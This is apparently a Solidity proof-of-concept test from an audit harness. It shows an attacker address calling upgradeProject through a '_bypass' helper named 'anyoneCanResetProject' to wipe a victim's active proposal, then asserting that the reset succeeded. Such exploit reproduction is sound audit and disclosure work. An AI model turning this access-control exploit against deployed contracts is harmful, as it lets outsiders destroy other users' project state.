// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_153_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        bytes32 pid = keccak256("victim-project-l04");

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");

        (, bytes32 proposalBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(proposalBefore != bytes32(0), "victim has no active proposal");

        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("anyoneCanResetProject", address(blueprint), data);
        assertTrue(ok, "unauthorized upgradeProject bypass failed");

        (, bytes32 proposalAfter,) = blueprint.getProjectInfo(pid);
        assertEq(proposalAfter, bytes32(0), "victim project was not reset");
    }
}
